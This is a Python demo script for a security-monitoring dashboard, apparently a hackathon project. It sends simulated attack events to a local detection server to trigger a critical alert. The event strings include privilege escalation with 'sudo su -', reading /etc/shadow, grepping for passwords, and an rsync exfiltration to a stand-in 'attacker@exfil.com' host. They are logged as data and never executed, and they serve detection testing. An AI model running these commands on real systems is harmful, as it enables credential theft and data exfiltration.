"""
Judge Demo: Guaranteed CRITICAL (High) Alert.
Run this during presentation - then show judges the SOC Dashboard.
Triggers: privilege escalation + /etc/shadow + 50MB+ exfil => Risk 70+, CRITICAL.
"""

import asyncio
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from client_agent.agent import send_batch, make_event, DEFAULT_USER, DEFAULT_HOST


async def main():
    base = os.getenv("SOC_SERVER", "http://localhost:8000")
    print("=" * 50)
    print("JUDGE DEMO - Triggering HIGH/CRITICAL Alert")
    print("=" * 50)

    # Events that guarantee CRITICAL: sudo + shadow + large upload (>50MB)
    events = [
        make_event("sudo su -", privilege_escalation=True, root_access=True, hour=2),
        make_event("cat /etc/shadow", file_path="/etc/shadow", hour=2),
        make_event("grep -r password /var/www/", hour=2),
        make_event("tar czf /tmp/backup.tar.gz /etc /home", hour=2),
        make_event(
            "rsync -avz /tmp/backup.tar.gz attacker@exfil.com:/data/",
            bytes_uploaded=80_000_000,  # 80 MB - triggers IDS + high risk
            hour=3,
        ),
    ]

    try:
        out = await send_batch(base, events, DEFAULT_USER, DEFAULT_HOST)
        score = out.get("risk_score", 0)
        severity = out.get("severity", "?")
        is_threat = out.get("is_threat", False)
        reasons = out.get("reasons", [])[:5]

        print("\n>>> Result:")
        print(f"    Risk Score: {score}")
        print(f"    Severity:   {severity}")
        print(f"    Is Threat:  {is_threat}")
        print(f"    Reasons:    {reasons}")
        print()
        if score >= 70 or str(severity).lower() == "critical":
            print("*** CRITICAL alert triggered. Check SOC Dashboard (Alerts) ***")
        else:
            print(">>> If alert not CRITICAL, check backend + AI models are loaded.")
        print("=" * 50)
    except Exception as e:
        print(f"Error: {e}")
        print("Make sure backend is running: uvicorn main:app --host 127.0.0.1 --port 8000")
        sys.exit(1)


if __name__ == "__main__":
    asyncio.run(main())
